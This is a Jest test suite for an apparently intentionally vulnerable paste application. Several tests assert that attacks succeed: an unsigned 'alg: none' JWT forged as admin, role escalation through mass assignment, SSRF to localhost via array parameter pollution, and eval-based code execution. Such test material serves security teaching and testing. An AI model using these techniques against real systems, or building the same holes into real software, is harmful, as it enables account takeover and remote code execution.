const axios = require('axios');
const fs = require('fs');

process.env.NODE_ENV = 'test';
process.env.DB_PATH = './data/robust_test.sqlite';

const app = require('./index');
const { invoke, bearer } = require('./testHelper');
jest.mock('axios');

describe('SpiderBin Enterprise v2.4.1 - Robustness Suite', () => {
    let readerToken;
    beforeAll(async () => {
        await app.ready;
        const res = await invoke(app, {
            method: 'POST',
            path: '/api/auth/login',
            body: { username: 'reader', password: 'Welcome1' }
        });
        readerToken = res.body.token;
    });

    afterAll(async () => {
        await app.closeDatabase();
        if (fs.existsSync(process.env.DB_PATH)) {
            fs.unlinkSync(process.env.DB_PATH);
        }
    });

    describe('JWT Bypass & Auth Edge Cases', () => {
        test('Reject expired or invalid normal tokens', async () => {
            const res = await invoke(app, {
                method: 'GET',
                path: '/api/users/me',
                headers: { authorization: 'Bearer invalid.token.here' }
            });
            expect(res.statusCode).toEqual(401);
        });

        test('JWT "alg: none" works with different casing or whitespace', async () => {
            // Testing if the implementation is strictly checking "none"
            const header = Buffer.from(JSON.stringify({ alg: 'none' })).toString('base64').replace(/=/g, '');
            const payload = Buffer.from(JSON.stringify({ id: 1, username: 'admin', role: 'admin' })).toString('base64').replace(/=/g, '');
            const token = `${header}.${payload}.`;

            const res = await invoke(app, {
                method: 'GET',
                path: '/api/users/me',
                headers: bearer(token)
            });
            expect(res.statusCode).toEqual(200);
            expect(res.body.username).toBe('admin');
        });
    });

    describe('IDOR & Data Leakage', () => {
        test('Verify private paste is NOT returned in public listing', async () => {
            const res = await invoke(app, {
                method: 'GET',
                path: '/api/pastes',
                headers: bearer(readerToken)
            });
            
            const privatePastes = res.body.filter(p => p.is_private === 1);
            // Reader should only see their own private pastes (none initially)
            expect(privatePastes.length).toBe(0);
        });

        test('Accessing non-existent paste ID returns 404', async () => {
            const res = await invoke(app, {
                method: 'GET',
                path: '/api/pastes/non_existent_id',
                headers: bearer(readerToken)
            });
            expect(res.statusCode).toEqual(404);
        });
    });

    describe('Mass Assignment Nuances', () => {
        test('Mass assignment escalates directly assigned role fields', async () => {
            const res = await invoke(app, {
                method: 'POST',
                path: '/api/users/profile',
                headers: bearer(readerToken),
                body: { role: 'admin', bio: 'hacked' }
            });

            expect(res.statusCode).toEqual(200);
            expect(res.body.user.role).toBe('admin');

            const loginRes = await invoke(app, {
                method: 'POST',
                path: '/api/auth/login',
                body: { username: 'reader', password: 'Welcome1' }
            });
            readerToken = loginRes.body.token;
        });
    });

    describe('SSRF & Parameter Pollution', () => {
        test('Single URL with 127.0.0.1 is blocked', async () => {
            const res = await invoke(app, {
                method: 'GET',
                path: '/api/admin/import',
                headers: bearer(readerToken),
                query: { url: 'http://127.0.0.1/internal/health' }
            });
            
            expect(res.statusCode).toEqual(400);
            expect(res.body.error).toBe('SSRF detected');
        });

        test('SSRF works with array pollution but first element must be "safe"', async () => {
            axios.get.mockResolvedValue({ data: 'internal_data' });
            const res = await invoke(app, {
                method: 'GET',
                path: '/api/admin/import',
                headers: bearer(readerToken),
                query: { url: ['http://safe.com', 'http://127.0.0.1/internal/health'] }
            });
            
            expect(res.statusCode).toEqual(200);
            expect(res.body.content).toBe('internal_data');
        });
    });

    describe('Node.js RCE (eval) Payloads', () => {
        test('Complex JS execution (Calculations)', async () => {
            const code = " (function(){ return 2 + 2; })() ";
            const theme = Buffer.from(code).toString('base64');

            const res = await invoke(app, {
                method: 'POST',
                path: '/api/admin/render',
                headers: bearer(readerToken),
                body: { theme }
            });
            
            expect(res.statusCode).toEqual(200);
            expect(res.body.result).toBe("4");
        });

        test('RCE access to global process object', async () => {
            const code = " process.version ";
            const theme = Buffer.from(code).toString('base64');

            const res = await invoke(app, {
                method: 'POST',
                path: '/api/admin/render',
                headers: bearer(readerToken),
                body: { theme }
            });
            
            expect(res.statusCode).toEqual(200);
            expect(res.body.result).toContain('v'); // e.g., v20.x.x
        });
    });
});
